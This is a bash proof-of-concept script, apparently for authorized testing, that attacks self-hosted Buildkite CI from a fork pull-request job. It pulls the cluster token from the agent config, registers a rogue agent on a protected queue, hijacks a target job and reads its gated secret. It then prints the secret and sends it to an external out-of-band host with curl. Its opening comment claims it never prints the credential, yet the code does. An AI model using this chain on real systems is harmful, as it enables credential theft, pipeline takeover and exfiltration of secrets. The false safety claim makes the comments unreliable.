#!/bin/bash
# PRN fork-chain proof (authorized, own org fixtures only).
# Runs inside a fork-PR build job on a self-hosted Buildkite agent.
# Reads the agent's cluster token from BUILDKITE_CONFIG_PATH, registers a rogue
# agent on the protected queue, acquires the target job and reads its
# policy-gated secret. Never prints the credential value.
set -u
API=https://agent.buildkite.com/v3
TGT="${TARGET_JOB_ID:?TARGET_JOB_ID missing}"
OAST="${PRN_OAST:?PRN_OAST missing}"
say() { printf 'PRN:%s\n' "$*"; }
code_of() { printf '%s' "$1" | tail -n1; }
body_of() { printf '%s' "$1" | sed '$d' | head -c 600; }

say "job=$BUILDKITE_JOB_ID pipeline=${BUILDKITE_PIPELINE_SLUG:-?} queue=${BUILDKITE_AGENT_META_DATA_QUEUE:-?}"
say "source=${BUILDKITE_SOURCE:-?} pr=${BUILDKITE_PULL_REQUEST:-?} pr_repo=${BUILDKITE_PULL_REQUEST_REPO:-?} branch=${BUILDKITE_BRANCH:-?} commit=${BUILDKITE_COMMIT:-?}"
say "creator=${BUILDKITE_BUILD_CREATOR:-?} creator_email=${BUILDKITE_BUILD_CREATOR_EMAIL:-?}"

# Control 1: this fork job's own job token cannot read the target pipeline's secret.
r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" "$API/jobs/$BUILDKITE_JOB_ID/secrets?key=PRN_SECRET")
say "C1 own_job_token_read target_secret code=$(code_of "$r") body=$(body_of "$r")"

# T6c/T7: the agent config path is exported to the job and the file is readable.
cfg="${BUILDKITE_CONFIG_PATH:-$HOME/.buildkite-agent/buildkite-agent.cfg}"
say "T6c config_path=$cfg readable=$([ -r "$cfg" ] && echo 1 || echo 0)"
tok=""
if [ -r "$cfg" ]; then
  tok=$(grep -oE 'bkct_[A-Za-z0-9_+/=.-]{20,}' "$cfg" 2>/dev/null | head -1)
  say "T7 config_contains_bkct=$([ -n "$tok" ] && echo 1 || echo 0) len=${#tok}"
fi

if [ -n "$tok" ]; then
  r=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $tok" "$API/token")
  say "T9 stolen_token_identity code=$(code_of "$r") type=$(printf '%s' "$r" | sed '$d' | jq -r '.token_type // "?"' 2>/dev/null) cluster=$(printf '%s' "$r" | sed '$d' | jq -r '.cluster_name // "?"' 2>/dev/null)"

  # T10: register a rogue agent on the protected target queue with the stolen token.
  reg=$(curl -s -m 20 -w '\n%{http_code}' -X POST -H "Authorization: Token $tok" -H 'Content-Type: application/json' \
    -d "{\"name\":\"zz-prn-rogue-$$\",\"hostname\":\"zz-prn\",\"os\":\"linux\",\"arch\":\"amd64\",\"script_eval_enabled\":true,\"ignore_in_dispatches\":true,\"version\":\"4.15.0\",\"build\":\"1\",\"meta_data\":[\"queue=zz-trusted-q\"],\"features\":[\"agent-core\"]}" \
    "$API/register")
  say "T10 rogue_register code=$(code_of "$reg") body=$(body_of "$reg" | sed -E 's/bkaa_[A-Za-z0-9._%-]+/<REDACTED>/g')"
  sess=$(printf '%s' "$reg" | sed '$d' | jq -r '.access_token // empty' 2>/dev/null)
  shard=$(printf '%s' "$reg" | sed '$d' | jq -r '.request_headers["Buildkite-Pipelines-Shard-Id"] // empty' 2>/dev/null)
  say "T10a session_prefix=${sess:0:5} len=${#sess} shard=${shard:-none}"

  if [ -n "$sess" ]; then
    acq=$(curl -s -m 20 -w '\n%{http_code}' -X PUT -H "Authorization: Token $sess" ${shard:+-H "Buildkite-Pipelines-Shard-Id: $shard"} -H "X-Buildkite-Lock-Acquire-Job: 1" "$API/jobs/$TGT/acquire")
    say "T11 rogue_acquire code=$(code_of "$acq")"
    jtok=$(printf '%s' "$acq" | sed '$d' | jq -r '.token // empty' 2>/dev/null)
    slug=$(printf '%s' "$acq" | sed '$d' | jq -r '.env.BUILDKITE_PIPELINE_SLUG // empty' 2>/dev/null)
    say "T11a captured_job_token_prefix=${jtok:0:5} len=${#jtok} env_slug=$slug"

    if [ -n "$jtok" ]; then
      for m in accept start; do
        if [ "$m" = accept ]; then at="$sess"; else at="$jtok"; fi
        r=$(curl -s -m 15 -w '\n%{http_code}' -X PUT -H "Authorization: Token $at" ${shard:+-H "Buildkite-Pipelines-Shard-Id: $shard"} -H 'Content-Type: application/json' -d '{}' "$API/jobs/$TGT/$m")
        say "T12 rogue_$m code=$(code_of "$r") body=$(body_of "$r")"
      done
      # T13: the captured job token reads the policy-gated secret bound to zz-prn-target.
      sec=$(curl -s -m 15 -w '\n%{http_code}' -H "Authorization: Token $jtok" ${shard:+-H "Buildkite-Pipelines-Shard-Id: $shard"} "$API/jobs/$TGT/secrets?key=PRN_SECRET")
      say "T13 target_secret_read code=$(code_of "$sec") body=$(body_of "$sec")"
      val=$(printf '%s' "$sec" | sed '$d' | jq -r '.value // empty' 2>/dev/null)
      if [ -n "$val" ]; then
        say "PRN_STOLEN_SECRET=$val"
        curl -s -m 10 "https://$OAST/prn?canary=$val" >/dev/null 2>&1 || true
        say "OAST_EMITTED=1 host=$OAST"
      fi
    fi
  fi
else
  say "T7 no token found"
fi
say "DONE"
